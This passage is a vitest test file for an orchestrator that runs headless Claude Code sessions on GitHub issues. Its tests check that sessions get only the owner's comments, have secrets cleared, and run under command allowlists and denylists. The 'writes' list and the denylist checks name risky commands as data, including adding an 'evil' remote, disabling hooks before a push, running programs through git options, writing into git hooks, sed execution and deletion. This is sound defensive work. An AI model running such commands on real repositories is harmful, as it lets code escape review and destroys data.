import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterAll, afterEach, beforeAll, describe, expect, it, vi } from "vitest";
import {
  allowedTools,
  bodyProblems,
  bootTime,
  branchFor,
  changedRemotes,
  checksState,
  claudeArgs,
  DENIED_TOOLS,
  dependencyChanges,
  dropMessage,
  fill,
  foreignAuthors,
  holdMessage,
  issueFile,
  launchedPid,
  launcher,
  markRequirements,
  migrationVerdict,
  openQuestions,
  planQueue,
  requiredChecks,
  sameBoot,
  schedulerXml,
  schtasksCreate,
  schtasksDelete,
  seedChanges,
  sensitiveChanges,
  sessionOutcome,
  sessionScript,
  sessionVariables,
  statusLines,
  verdict,
  withReviewedCommit,
  withSessionVariables,
} from "../scripts/lib/orchestrator.mjs";
import { DryRun, installPaths, isPaused, MUTATING_OPS, pause, primaryOf, realOps, stateStore, takeLock, unpause } from "../scripts/orchestrator.mjs";

vi.setConfig({ testTimeout: 60_000, hookTimeout: 60_000 });

const root = path.resolve(import.meta.dirname, "..");
const read = (file: string) => fs.readFileSync(path.join(root, file), "utf8");
const temps: string[] = [];
const temp = () => {
  const dir = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), "orchestrator-")));
  temps.push(dir);
  return dir;
};
afterEach(() => {
  for (const dir of temps.splice(0)) fs.rmSync(dir, { recursive: true, force: true, maxRetries: 60, retryDelay: 500 });
});

const OWNER = "owner";
const issue = (number: number, createdAt: string, labels: string[], body = "## Goal\n\nx\n", author = OWNER, comments: { author: { login: string } }[] = []) => ({
  number,
  title: `Task ${number}`,
  createdAt,
  labels: labels.map((name) => ({ name })),
  body,
  author: { login: author },
  comments,
});

describe("spec 0040: the queue and who is listened to", () => {
  it("AC-1: takes open issues labelled task and auto, oldest first", () => {
    const queue = planQueue([issue(9, "2026-12-03T00:00:00Z", ["task", "auto"]), issue(12, "2026-12-01T00:00:00Z", ["auto", "task"]), issue(3, "2026-12-02T00:00:00Z", ["task"])], OWNER);
    expect(queue.map((item) => item.number)).toEqual([12, 3, 9]);
    expect(queue.filter((item) => !item.why).map((item) => item.number)).toEqual([12, 9]);
    expect(queue.find((item) => item.number === 3)?.why).toMatch(/not labelled both task and auto/);
  });

  it("AC-1: does not start an issue labelled in progress, opened by someone else, commented on by someone else, or with open questions", () => {
    const at = "2026-12-01T00:00:00Z";
    const [progress, stranger, commented, questions] = planQueue(
      [
        issue(1, at, ["task", "auto", "in progress"]),
        issue(2, at, ["task", "auto"], "## Goal\n\nx\n", "stranger"),
        issue(3, at, ["task", "auto"], "## Goal\n\nx\n", OWNER, [{ author: { login: OWNER } }, { author: { login: "drive-by" } }]),
        issue(4, at, ["task", "auto"], "## Goal\n\nx\n\n## Open questions\n\n- Which colour?\n\n## Notes\n\ny\n"),
      ],
      OWNER,
    );
    expect(progress.why).toMatch(/in progress.*someone is already on it/);
    expect(stranger.why).toBe("opened by stranger, not by the repository owner");
    expect(commented.why).toBe("it has comments by drive-by, which a session must not read");
    expect(questions.why).toMatch(/Open questions are not settled: - Which colour\?/);
  });

  it("AC-1: an Open questions section with only the template's comment, or none at all, is settled", () => {
    expect(openQuestions("## Open questions\n\n<!-- Decisions still needed -->\n\n## Notes\n\nn")).toBe("");
    expect(openQuestions("## Goal\n\nx")).toBe("");
    expect(openQuestions("## Open questions\n\n### Colour\n\nRed or blue?\n")).toMatch(/Red or blue/);
    expect(openQuestions("## Open questions\r\n\r\nNone yet?\r\n# Next")).toBe("None yet?");
  });

  it("AC-4: finds every author who is not the owner, on an issue and on a pull request, and gives a session only the owner's comments", () => {
    expect(foreignAuthors({ author: { login: OWNER }, comments: [{ author: { login: "a" } }, { author: { login: OWNER } }, { author: { login: "a" } }], reviews: [{ author: { login: "b" } }] }, OWNER)).toEqual(["a", "b"]);
    expect(foreignAuthors({ author: { login: "c" } }, OWNER)).toEqual(["c"]);
    const file = issueFile({ number: 7, title: "T", body: "Body\n", comments: [{ author: { login: OWNER }, body: "Mine", createdAt: "2026-12-01" }, { author: { login: "x" }, body: "Not mine" }] }, OWNER);
    expect(file).toBe("# #7: T\n\nBody\n\n## Comment by the owner, 2026-12-01\n\nMine\n");
  });

  it("AC-2: ticks off and strikes requirements from the session's file, once, and names the ones it cannot find", () => {
    const body = "## Requirements\n\n- [ ] **R-1**: one\n- [ ] **R-2**: two\n- [ ] **R-10**: ten\n";
    const first = markRequirements(body, "R-1: done\nR-2: struck: dropped with the owner\nR-7: done\nnot a mark\n");
    expect(first.body).toBe("## Requirements\n\n- [x] **R-1**: one\n- [ ] ~~**R-2**: two~~ (struck: dropped with the owner)\n- [ ] **R-10**: ten\n");
    expect(first.unknown).toEqual(["R-7"]);
    expect(markRequirements(first.body, "R-1: done\nR-2: struck: dropped with the owner\n")).toEqual({ body: first.body, unknown: [] });
  });
});

describe("spec 0040: branches, boots and verdicts", () => {
  it("AC-2: a task's branch is tasks/<N>-<slug of its title>", () => {
    expect(branchFor(154, "Task orchestrator: carry auto tasks through the workflow")).toBe("tasks/154-task-orchestrator-carry-auto-tasks");
    expect(branchFor(7, "Árvíztűrő tükörfúrógép!")).toBe("tasks/7-arvizturo-tukorfurogep");
    expect(branchFor(8, "???")).toBe("tasks/8-task");
    expect(branchFor(9, "x".repeat(60))).toBe(`tasks/9-${"x".repeat(40)}`);
  });

  it("AC-13: the boot is the boot time rounded to the minute, the same within two minutes", () => {
    const now = Date.parse("2026-12-16T12:00:00Z");
    const boot = bootTime(now, 3600.4);
    expect(boot).toBe(Date.parse("2026-12-16T11:00:00Z"));
    expect(sameBoot(boot, bootTime(now + 5 * 60_000, 3600.4 + 5 * 60 + 0.7))).toBe(true);
    expect(sameBoot(boot, bootTime(now + 60 * 60_000, 120))).toBe(false);
    expect(sameBoot(boot, undefined)).toBe(false);
  });

  it("AC-5: reads the verdict from the last verdict line", () => {
    expect(verdict("Done.\n\nORCH-OK")).toEqual({ kind: "ok" });
    expect(verdict("text\n`ORCH-STOP: Which table owns this?`\n")).toEqual({ kind: "stop", reason: "Which table owns this?" });
    expect(verdict("report\nORCH-REVIEW: findings")).toEqual({ kind: "findings" });
    expect(verdict("report\n**ORCH-REVIEW: no findings**")).toEqual({ kind: "clean" });
    expect(verdict("I will end with ORCH-OK later")).toBeNull();
    expect(migrationVerdict("x\nORCH-MIGRATIONS: compatible\nORCH-REVIEW: findings")).toBe("compatible");
    expect(migrationVerdict("ORCH-MIGRATIONS: not compatible: drops a column in use")).toBe("not compatible");
    expect(migrationVerdict("no line")).toBeNull();
  });

  it("AC-5, AC-16: judges a session by its JSON result: verdict, error, missing verdict, denied tool calls", () => {
    const result = (fields: object) => JSON.stringify({ type: "result", subtype: "success", is_error: false, session_id: "s", ...fields });
    expect(sessionOutcome(result({ result: "ok\nORCH-OK" }), "0\n", "build")).toMatchObject({ ok: true, verdict: { kind: "ok" } });
    expect(sessionOutcome(`noise\n${result({ result: "r\nORCH-REVIEW: no findings" })}`, "0", "review")).toMatchObject({ ok: true, verdict: { kind: "clean" } });
    expect(sessionOutcome(result({ result: "ORCH-OK" }), "0", "review")).toMatchObject({ ok: false, problem: expect.stringMatching(/without its verdict line/) });
    expect(sessionOutcome(result({ result: "all done" }), "0", "build")).toMatchObject({ ok: false, problem: expect.stringMatching(/without its verdict line/) });
    expect(sessionOutcome(result({ is_error: true, result: "Failed to authenticate" }), "1", "build")).toMatchObject({ ok: false, problem: expect.stringMatching(/session failed: Failed to authenticate/) });
    expect(sessionOutcome("", "1\r\n", "build")).toMatchObject({ ok: false, problem: expect.stringMatching(/exit code 1\) without a result/) });
    const denied = sessionOutcome(result({ result: "ORCH-OK", permission_denials: [{ tool_name: "Bash", tool_input: { command: "gh pr merge 5" } }, { tool_name: "Bash", tool_input: { command: "git push" } }] }), "0", "build");
    expect(denied).toMatchObject({ ok: false, deniedTools: ["Bash"], denied: ["Bash gh pr merge 5", "Bash git push"] });
  });
});

const ruleRegExp = (pattern: string) => new RegExp(`^${pattern.split("*").map((part) => part.replace(/[.+?^${}()|[\]\\]/g, "\\$&")).join(".*")}$`);
const allows = (rules: string[], command: string) =>
  rules.some((rule) => {
    const pattern = /^Bash\((.*)\)$/.exec(rule)?.[1];
    return pattern !== undefined && ruleRegExp(pattern).test(command);
  });
const permitted = (role: string, command: string) => allows(allowedTools(role), command) && !allows(DENIED_TOOLS, command);
const commandsIn = (text: string) => [...text.matchAll(/`((?:git|npm|npx|node|gh) [^`]+)`/g)].map((m) => m[1]);

describe("spec 0040: the Claude sessions", () => {
  const builder = claudeArgs({ role: "build", sessionId: "11111111-2222-4333-8444-555555555555", addDir: "/state/tasks/160", name: "orchestrator #160 build" });
  const reviewer = claudeArgs({ role: "review", sessionId: "id", appendSystemPrompt: "End with\nORCH-REVIEW." });
  const after = (args: string[], flag: string) => args[args.indexOf(flag) + 1];

  it("AC-3: print mode with JSON output and a session id chosen beforehand; a resume continues that id", () => {
    expect(builder.slice(0, 3)).toEqual(["-p", "--output-format", "json"]);
    expect(after(builder, "--session-id")).toBe("11111111-2222-4333-8444-555555555555");
    expect(builder).not.toContain("--resume");
    const resumed = claudeArgs({ role: "build", sessionId: "abc", resume: true, name: "x" });
    expect(after(resumed, "--resume")).toBe("abc");
    expect(resumed).not.toContain("--session-id");
    expect(resumed).not.toContain("--name");
  });

  it("AC-4: no MCP servers, only the project's settings, acceptEdits, nothing that would prompt; the secrets are cleared", () => {
    for (const args of [builder, reviewer]) {
      expect(args).toContain("--strict-mcp-config");
      expect(args).not.toContain("--mcp-config");
      expect(after(args, "--setting-sources")).toBe("project");
      expect(after(args, "--permission-mode")).toBe("acceptEdits");
      expect(after(args, "--permission-prompts")).toBe("none");
      expect(args.join(" ")).not.toMatch(/dangerously|bypassPermissions/);
    }
    expect(after(builder, "--add-dir")).toBe("/state/tasks/160");
    expect(sessionVariables({ PATH: "/bin", TELEGRAM_BOT_TOKEN: "t", NEXT_PUBLIC_SUPABASE_URL: "u", "ProgramFiles(x86)": "p" })).toEqual({
      set: { ENABLE_CLAUDEAI_MCP_SERVERS: "false", KEKTURA_ORCHESTRATOR_SESSION: "1" },
      clear: ["NEXT_PUBLIC_SUPABASE_URL", "SUPABASE_ACCESS_TOKEN", "SUPABASE_DB_URL", "SUPABASE_SERVICE_ROLE_KEY", "TELEGRAM_BOT_TOKEN", "TELEGRAM_CHAT_ID"],
    });
    const posix = sessionScript("linux", { cwd: "/r", claude: "claude", args: ["-p"], prompt: "/p", out: "/o", err: "/e", exit: "/x", variables: sessionVariables({}) });
    expect(posix).toContain("export KEKTURA_ORCHESTRATOR_SESSION='1'\n");
    expect(posix).toContain("unset TELEGRAM_BOT_TOKEN\n");
    expect(withSessionVariables({ PATH: "/bin", TELEGRAM_CHAT_ID: "c", SUPABASE_DB_URL: "d" })).toEqual({ PATH: "/bin", ENABLE_CLAUDEAI_MCP_SERVERS: "false", KEKTURA_ORCHESTRATOR_SESSION: "1" });
  });

  const writes = [
    "git push origin main",
    "git push -u origin tasks/1-x",
    "git -C . push production HEAD:main",
    "git -c core.hooksPath=/dev/null push production main",
    "git remote add evil https://example.com/x.git",
    "git config alias.ship push",
    "git ship",
    "git fetch production",
    "git merge origin/main",
    "git worktree add ../elsewhere",
    "git grep -Ocalc pattern",
    "git grep -nOecho x",
    "git difftool -y --extcmd=calc HEAD~1",
    "git show-ref",
    "git log -1 --output=.git/hooks/pre-commit",
    "git diff --out=x HEAD",
    "git show --output=x",
    "git grep --op=echo x",
    "find . -delete",
    "find -exec rm {} +",
    "sed -n '1e echo x' f",
    "sed -n -i 'w /tmp/x' f",
    "gh pr merge 5 --merge",
    "gh api -X PUT repos/a1mirr/kektura/pulls/5/merge",
    "gh issue edit 160 161 --add-label auto",
    "gh issue comment 160 --body hi",
    "gh pr create --fill",
    "gh pr edit 5 --body x",
    "npm run tidy -- --apply",
    "npm run screenshots",
    "npm exec some-package",
    "node -e 1",
    "npx some-package",
    "curl https://example.com",
  ];

  it("AC-4: matched the way Claude Code matches Bash rules, the builder's allowlist lets through no push, remote, config, merge, worktree or GitHub write", () => {
    for (const command of writes) expect(permitted("build", command), command).toBe(false);
    for (const command of [
      "git status --short",
      "git log --oneline -5",
      "git add src/a.ts",
      'git commit -m "Do it"',
      "git restore src/a.ts",
      "npm run check",
      "npm run types:gen",
      "npm run testdb:reset",
      "npm test -- tests/a.test.ts",
      "npx vitest run tests/a.test.ts",
      "npm run build",
      "npx tsc --noEmit",
      "npx tsc --noEmit -p tsconfig.json",
      "npx eslint",
      "npx eslint src/lib",
      "npx vitest run",
      "mkdir -p src/lib/new",
      "git stash",
      "git stash push -m wip",
      "git stash pop",
      "git stash list",
      'grep -rn -- "--admin" .',
      "node scripts/build-data.mjs stamps.gpx route.gpx",
    ]) {
      expect(permitted("build", command), command).toBe(true);
    }
    expect(allowedTools("build").filter((tool) => /^Bash\(gh /.test(tool))).toEqual([]);
    expect(allowedTools("build").filter((tool) => /npm (install|ci|i)\b/.test(tool))).toEqual([]);
    for (const command of ["git push origin x", "git -C . status", "git -c a=b log", "git grep -Ocalc x", "git grep x --open-files-in-pager=calc", "git grep -n x -Ocalc", "git grep -nOecho x", "git grep --op=echo x", "git log --output=x", "git diff --out=x HEAD", "git grep -n x --open-files-in-pager=calc", "gh pr merge 1", "gh pr merge 5 --admin", "gh api repos", "npm install", "npm install left-pad", "npm i", "npm i left-pad", "npm ci"]) {
      expect(allows(DENIED_TOOLS, command), command).toBe(true);
    }
    expect(builder.slice(builder.indexOf("--disallowedTools") + 1, builder.indexOf("--disallowedTools") + 1 + DENIED_TOOLS.length)).toEqual(DENIED_TOOLS);
  });

  it("AC-4: the reviewer is the fresh-reviewer agent with reading commands only and no GitHub access, and the verdict format in its system prompt", () => {
    expect(after(reviewer, "--agent")).toBe("fresh-reviewer");
    for (const command of [...writes, "git commit -m x", "git add .", "npm run lint", "git fetch origin feature", "gh issue view 160 --comments", "gh pr view --json body", "gh pr diff 5"]) {
      expect(permitted("review", command), command).toBe(false);
    }
    for (const command of ["git fetch origin", "git diff origin/main...HEAD", "grep -rn friends specs/", 'grep -rn -- "-O" scripts', 'grep -rn -- "--admin" scripts', "git branch --show-current", "npm run check"]) {
      expect(permitted("review", command), command).toBe(true);
    }
    expect(allowedTools("review").filter((tool) => /^(Edit|Write|NotebookEdit)$|^Bash\(gh /.test(tool))).toEqual([]);
    expect(after(reviewer, "--append-system-prompt")).toBe("End with ORCH-REVIEW.");
  });

  it("AC-4, AC-5: every command the prompts tell a session to run is allowed for its role; the reviewer's GitHub commands are replaced by files", () => {
    const sample = (command: string) => command.replace(/\{\{REVIEWED\}\}/g, "abc1234").replace(/<base>/g, "origin/main").replace(/ N\b/g, " 160");
    const runs = (role: string, command: string) => permitted(role, command) || permitted(role, `${command} x`);
    const builderCommands = ["build", "fix", "continue"].flatMap((name) => commandsIn(read(`scripts/orchestrator/${name}.md`)));
    expect(builderCommands).toEqual(expect.arrayContaining(["git status", "npm run check"]));
    for (const command of builderCommands) expect(runs("build", sample(command)), command).toBe(true);
    const review = read("scripts/orchestrator/review.md");
    const replaced = ["gh issue view", "gh pr view"];
    for (const command of replaced) expect(review).toContain(`\`${command}\``);
    const brief = read(".claude/agents/fresh-reviewer.md");
    const steps = brief.slice(brief.indexOf("## How to review"), brief.indexOf("## What to look for"));
    const told = [...commandsIn(review), ...commandsIn(steps)].filter((command) => !replaced.some((gh) => command.startsWith(gh)) && command !== "npm run e2e");
    expect(told).toEqual(expect.arrayContaining(["git fetch origin", "npm run check"]));
    for (const command of told) expect(runs("review", sample(command)), command).toBe(true);
  });

  it("AC-5: the prompts are files in the repository; the builder's and the fixer's ask for the verdict line and read the task from the orchestrator's file", () => {
    for (const name of ["build", "fix"]) {
      const text = read(`scripts/orchestrator/${name}.md`);
      expect(text, name).toMatch(/^ORCH-OK$/m);
      expect(text, name).toMatch(/^ORCH-STOP: </m);
      expect(text, name).toMatch(/Do not push, do not touch GitHub/);
      expect(text, name).toContain("{{ISSUE_FILE}}");
      expect(text, name).toContain("{{REQUIREMENTS_FILE}}");
      expect(text, name).not.toMatch(/gh issue/);
    }
    expect(read("scripts/orchestrator/fix.md")).toContain("{{REPORT_FILE}}");
    expect(read("scripts/orchestrator/continue.md")).toMatch(/carry on from where you stopped/);
    const review = read("scripts/orchestrator/review.md");
    expect(review).toMatch(/ORCH-REVIEW: no findings/);
    expect(review).toMatch(/ORCH-MIGRATIONS: compatible/);
    expect(review).toContain("{{ISSUE_FILE}}");
    expect(review).toContain("{{PR_FILE}}");
    expect(review).toMatch(/It has no GitHub access/);
    expect(review, "it goes through a batch file argument").not.toMatch(/["%]/);
    expect(() => fill("#{{NUMBER}} {{MISSING}}", { NUMBER: 1 })).toThrow(/MISSING/);
    expect(fill("#{{NUMBER}} on {{BRANCH}}", { NUMBER: 3, BRANCH: "tasks/3-x" })).toBe("#3 on tasks/3-x");
  });

  it("AC-3, AC-4: on Windows a batch file sets the marker, clears the secrets and runs claude with its prompt on stdin; WMI starts it", () => {
    const variables = { set: { A: "1" }, clear: ["TELEGRAM_BOT_TOKEN"] };
    const script = sessionScript("win32", { cwd: "C:\\r\\wt", claude: "claude", args: ["-p", "--allowedTools", "Bash(git *)", "Read"], prompt: "C:\\s\\p.md", out: "C:\\s\\o.json", err: "C:\\s\\e.log", exit: "C:\\s\\x.exit", variables });
    expect(script.split("\r\n")).toEqual([
      "@echo off",
      'set "A=1"',
      'set "TELEGRAM_BOT_TOKEN="',
      "cd /d C:\\r\\wt",
      'call claude -p --allowedTools "Bash(git *)" Read < C:\\s\\p.md > C:\\s\\o.json 2> C:\\s\\e.log',
      ">C:\\s\\x.exit echo %ERRORLEVEL%",
      "",
    ]);
    const files = { cwd: "c", claude: "claude", prompt: "p", out: "o", err: "e", exit: "x", variables };
    expect(() => sessionScript("win32", { ...files, args: ['say "hi"'] })).toThrow(/batch file/);
    expect(() => sessionScript("win32", { ...files, args: ["%PATH%"] })).toThrow(/batch file/);
    expect(launcher("win32", { ps1: "C:\\r\\scripts\\orchestrator\\start-hidden.ps1", script: "C:\\s\\run.cmd", cwd: "C:\\wt" })).toEqual({
      command: "powershell.exe",
      args: ["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass", "-File", "C:\\r\\scripts\\orchestrator\\start-hidden.ps1", "-Script", "C:\\s\\run.cmd", "-Directory", "C:\\wt"],
      image: "cmd.exe",
      detached: false,
    });
    const ps1 = read("scripts/orchestrator/start-hidden.ps1");
    expect(ps1).toMatch(/Invoke-CimMethod -ClassName Win32_Process -MethodName Create/);
    expect(ps1).toMatch(/ShowWindow = \[uint16\]0/);
    expect(ps1).not.toMatch(/EnvironmentVariables/);
    expect(launchedPid("noise\npid=4242\r\n")).toBe(4242);
    expect(launchedPid("Win32_Process.Create returned 9")).toBeNull();
    expect(read("scripts/orchestrator/hidden.vbs")).toMatch(/shell\.Run\(Trim\(line\), 0, True\)/);
  });

  it("AC-3, AC-4: the launch really runs the session out of the tick's process, with the session marker set", async () => {
    const dir = temp();
    const isWindows = process.platform === "win32";
    const fake = path.join(dir, isWindows ? "fake-claude.cmd" : "fake-claude.sh");
    const node = `"${process.execPath}"`;
    const program = `let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{console.log(JSON.stringify({type:'result',is_error:false,result:'prompt '+s.trim()+' marker '+process.env.KEKTURA_ORCHESTRATOR_SESSION+' args '+process.argv.slice(1).join('|')+'\\nORCH-OK'}));console.error('to stderr')})`;
    fs.writeFileSync(fake, isWindows ? `@echo off\r\n${node} -e "${program}" -- %*\r\n` : `#!/bin/sh\n${node} -e "${program}" -- "$@"\n`);
    if (!isWindows) fs.chmodSync(fake, 0o755);
    const base = path.join(dir, "session");
    const files = { prompt: `${base}.prompt.md`, out: `${base}.json`, err: `${base}.log`, exit: `${base}.exit`, script: `${base}.${isWindows ? "cmd" : "sh"}` };
    const ops = realOps({ primary: dir, scriptRoot: root, dryRun: false, say: () => {}, claude: fake });
    const pid = ops.launch({ cwd: dir, args: ["-p", "--allowedTools", "Bash(npm run *)", "Read", "--name", "orchestrator #1 build"], prompt: "hello & <world>\n", files });
    expect(pid).toBeGreaterThan(0);
    const exitCode = () => (fs.existsSync(files.exit) ? fs.readFileSync(files.exit, "utf8").trim() : "");
    for (let i = 0; i < 150 && !exitCode(); i++) await new Promise((resolve) => setTimeout(resolve, 200));
    expect(exitCode()).toBe("0");
    const outcome = sessionOutcome(fs.readFileSync(files.out, "utf8"), "0", "build");
    expect(outcome).toMatchObject({ ok: true, verdict: { kind: "ok" } });
    expect(outcome.text).toContain("prompt hello & <world> marker 1 args -p|--allowedTools|Bash(npm run *)|Read|--name|orchestrator #1 build");
    expect(fs.readFileSync(files.err, "utf8")).toMatch(/to stderr/);
    const running = () => {
      try {
        process.kill(pid, 0);
        return true;
      } catch {
        return false;
      }
    };
    // Windows refuses to delete a folder that a running process has as its working directory.
    for (let i = 0; i < 300 && running(); i++) await new Promise((resolve) => setTimeout(resolve, 100));
    expect(running(), "the session's process ended").toBe(false);
  });
});

describe("spec 0040: CI, guards and the pull request description", () => {
  const required: string[] = requiredChecks(JSON.parse(read(".github/rulesets/protect-main.json")));
  const pass = (name: string) => ({ name, bucket: "pass" });

  it("AC-9: the required checks are the ruleset's", () => {
    expect(required).toEqual(expect.arrayContaining(["Typecheck, lint, unit tests", "End-to-end tests", "Review recorded"]));
  });

  it("AC-7: waits while a required check is missing or running, passes a skipped one, names the failed ones", () => {
    expect(checksState([], required).state).toBe("pending");
    expect(checksState(required.slice(1).map(pass), required)).toEqual({ state: "pending", names: [required[0]] });
    expect(checksState([...required.map(pass), { name: "End-to-end tests", bucket: "pending" }], required).state).toBe("pending");
    expect(checksState(required.map((name) => (name === "End-to-end tests" ? { name, bucket: "skipping" } : pass(name))), required)).toEqual({ state: "pass", names: [] });
    expect(checksState(required.map((name) => (name === "Review recorded" ? { name, bucket: "fail" } : pass(name))), required)).toEqual({ state: "fail", names: ["Review recorded"] });
  });

  it("AC-16: sensitive files, package scripts, seeds and changed remotes are recognised", () => {
    const files = ["src/a.ts", ".githooks/guard.mjs", ".github/workflows/ci.yml", ".claude/settings.json", "scripts/orchestrator/build.md", "scripts/orchestrator.mjs", "scripts/tidy.mjs", "scripts/build-data.mjs", "package.json", "supabase/seed.sql", "supabase/seed_extra.sql", "supabase/migrations/0160_x.sql"];
    expect(sensitiveChanges(files, false)).toEqual([".githooks/guard.mjs", ".github/workflows/ci.yml", ".claude/settings.json", "scripts/orchestrator/build.md", "scripts/orchestrator.mjs", "scripts/tidy.mjs"]);
    expect(sensitiveChanges(["src/a.ts"], true)).toEqual(["package.json (scripts)"]);
    expect(seedChanges(files)).toEqual(["supabase/seed.sql", "supabase/seed_extra.sql"]);
    expect(dependencyChanges([...files, "package-lock.json"])).toEqual(["package.json", "package-lock.json"]);
    expect(changedRemotes({ production: "a", backup: "b", gone: "c" }, { production: "x", backup: "b", gone: null })).toEqual(["production"]);
    expect(changedRemotes({ production: null }, { production: "x" })).toEqual([]);
    expect(changedRemotes(undefined, { production: "x" })).toEqual([]);
  });

  it("AC-6: puts the reviewed commit on the Reviewed commit line, and says the review is ahead before one", () => {
    const template = read(".github/pull_request_template.md");
    const before = withReviewedCommit(template, null);
    expect(before).toMatch(/^Reviewed commit: `<short sha>` \(the fresh-context review is still ahead\)$/m);
    const after = withReviewedCommit(before, "abcdef0123456789abcdef0123456789abcdef01");
    expect(after).toMatch(/^Reviewed commit: `abcdef0`$/m);
    expect(after.match(/^Reviewed commit:/gm)).toHaveLength(1);
    expect(withReviewedCommit("Closes #3\n", "1234567")).toMatch(/## Review findings\n\nReviewed commit: `1234567`\n$/);
  });

  it("AC-2: a description needs Closes #N and a filled Spec changes section", () => {
    const template = read(".github/pull_request_template.md");
    expect(bodyProblems(template, 160)).toEqual(['no "Closes #160" line', 'an empty "Spec changes" section']);
    const filled = template.replace(/^Closes #$/m, "Closes #160").replace("## Spec changes\n", "## Spec changes\n\nSpec 0040: new.\n");
    expect(bodyProblems(filled, 160)).toEqual([]);
    expect(bodyProblems(filled, 16)).toEqual(['no "Closes #16" line']);
  });

  it("AC-16, AC-22: the hold comment names the step, the reason, resume and drop, without a local path; the drop comment names what is left", () => {
    const text = holdMessage({ number: 160, step: "review", reason: "the review-round limit is reached", logs: ".claude/orchestrator/logs" });
    expect(text).toMatch(/#160 on hold at the step "review"/);
    expect(text).toContain("> the review-round limit is reached");
    expect(text).toContain("node scripts/orchestrator.mjs resume 160");
    expect(text).toContain("`drop 160` gives it up");
    expect(dropMessage({ number: 160, step: "ci", branch: "tasks/160-x", pr: 200 })).toBe(
      'The task orchestrator (spec 0040) dropped #160 at the step "ci" on the owner\'s command and took the labels `auto` and `in progress` off it. The branch `tasks/160-x` and pull request #200 are left as they are.',
    );
    expect(text).not.toMatch(/[A-Z]:\\|\/Users\/|\/home\//);
  });
});

describe("spec 0040: the scheduled task", () => {
  const options = {
    userId: "PC\\owner",
    wscript: "C:\\Windows\\System32\\wscript.exe",
    vbs: "C:\\Personal\\kektura\\scripts\\orchestrator\\hidden.vbs",
    node: "C:\\Program Files\\nodejs\\node.exe",
    script: "C:\\Personal\\kektura\\scripts\\orchestrator.mjs",
    workingDirectory: "C:\\Personal\\kektura",
    start: "2026-12-16T12:00:00",
  };
  const xml = schedulerXml(options);

  it("AC-20: runs a tick at logon and every 10 minutes, one at a time, also after a missed start, and stops a tick after 20 minutes", () => {
    expect(xml).toMatch(/<LogonTrigger><Enabled>true<\/Enabled><UserId>PC\\owner<\/UserId><Repetition><Interval>PT10M<\/Interval>/);
    expect(xml).toMatch(/<TimeTrigger><Enabled>true<\/Enabled><StartBoundary>2026-12-16T12:00:00<\/StartBoundary><Repetition><Interval>PT10M<\/Interval>/);
    expect(xml).not.toMatch(/<Duration>/);
    expect(xml).toContain("<MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>");
    expect(xml).toContain("<StartWhenAvailable>true</StartWhenAvailable>");
    expect(xml).toContain("<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>");
    expect(xml).toContain("<LogonType>InteractiveToken</LogonType>");
    expect(xml).toContain("<ExecutionTimeLimit>PT20M</ExecutionTimeLimit>");
  });

  it("AC-20: starts node through wscript and the hidden launcher, so no console window shows and nothing takes the focus", () => {
    expect(xml).toContain("<Command>C:\\Windows\\System32\\wscript.exe</Command>");
    expect(xml).toContain("<Arguments>//B //Nologo C:\\Personal\\kektura\\scripts\\orchestrator\\hidden.vbs &quot;C:\\Program Files\\nodejs\\node.exe&quot; C:\\Personal\\kektura\\scripts\\orchestrator.mjs tick</Arguments>");
    expect(xml).toContain("<WorkingDirectory>C:\\Personal\\kektura</WorkingDirectory>");
    expect(xml).not.toMatch(/powershell|cmd\.exe/i);
    expect(schtasksCreate("C:\\s\\task.xml")).toEqual(["/Create", "/TN", "Kektura orchestrator", "/XML", "C:\\s\\task.xml", "/F"]);
    expect(schtasksDelete()).toEqual(["/Delete", "/TN", "Kektura orchestrator", "/F"]);
  });
});

describe("spec 0040: state on disk", () => {
  it("AC-11: state.json is replaced through a temporary file, the journal only grows, and the folder ignores itself", () => {
    const dir = path.join(temp(), ".claude", "orchestrator");
    const store = stateStore(dir);
    expect(store.read()).toEqual({ version: 1, task: null, history: [] });
    store.write({ version: 1, task: null, history: [] });
    store.write({ version: 1, task: null, history: [{ number: 1 }] });
    expect(store.read().history).toEqual([{ number: 1 }]);
    expect(fs.readdirSync(dir).sort()).toEqual([".gitignore", "state.json"]);
    expect(fs.readFileSync(path.join(dir, ".gitignore"), "utf8")).toBe("*\n");
    store.journal({ event: "a" });
    store.journal({ event: "b" });
    expect(fs.readFileSync(path.join(dir, "progress.ndjson"), "utf8").trim().split("\n").map((line) => JSON.parse(line).event)).toEqual(["a", "b"]);
  });

  it("AC-11: a state.json that is not JSON stops the tick instead of starting over", () => {
    const dir = temp();
    fs.writeFileSync(path.join(dir, "state.json"), '{"task": {"step": "mer');
    expect(() => stateStore(dir).read()).toThrow(/not valid JSON: fix or remove it by hand/);
  });

  it("AC-11: .claude/orchestrator/ is ignored by git", () => {
    expect(read(".gitignore")).toMatch(/^\/\.claude\/orchestrator\/$/m);
  });

  it("AC-17: the pause is a file of its own, apart from state.json", () => {
    const dir = temp();
    expect(isPaused(dir)).toBe(false);
    pause(dir);
    stateStore(dir).write({ version: 1, task: null, history: [] });
    expect(isPaused(dir)).toBe(true);
    expect(fs.existsSync(path.join(dir, "paused"))).toBe(true);
    unpause(dir);
    expect(isPaused(dir)).toBe(false);
    expect(() => unpause(dir)).toThrow(/Not paused/);
  });

  it("AC-12: a second tick gets no lock while the holder lives; a dead holder or one from another boot is taken over", () => {
    const dir = temp();
    const living = new Set([111]);
    const alive = (pid: number, boot: number) => boot === 1 && living.has(pid);
    const first = takeLock(dir, { pid: 111, boot: 1, now: Date.now(), alive });
    expect(first).not.toBeNull();
    expect(JSON.parse(fs.readFileSync(path.join(dir, "lock"), "utf8"))).toMatchObject({ pid: 111, boot: 1 });
    expect(takeLock(dir, { pid: 222, boot: 1, now: Date.now(), alive })).toBeNull();
    living.delete(111);
    const second = takeLock(dir, { pid: 222, boot: 1, now: Date.now(), alive });
    expect(second).not.toBeNull();
    expect(JSON.parse(fs.readFileSync(path.join(dir, "lock"), "utf8")).pid).toBe(222);
    living.add(222);
    expect(takeLock(dir, { pid: 333, boot: 2, now: Date.now(), alive: (pid: number, boot: number) => boot === 2 && living.has(pid) })).not.toBeNull();
    second?.release();
    first?.release();
  });

  it("AC-12: an unreadable lock is left alone for a minute (its tick may be writing it), then taken over", () => {
    const dir = temp();
    fs.writeFileSync(path.join(dir, "lock"), "");
    const alive = () => true;
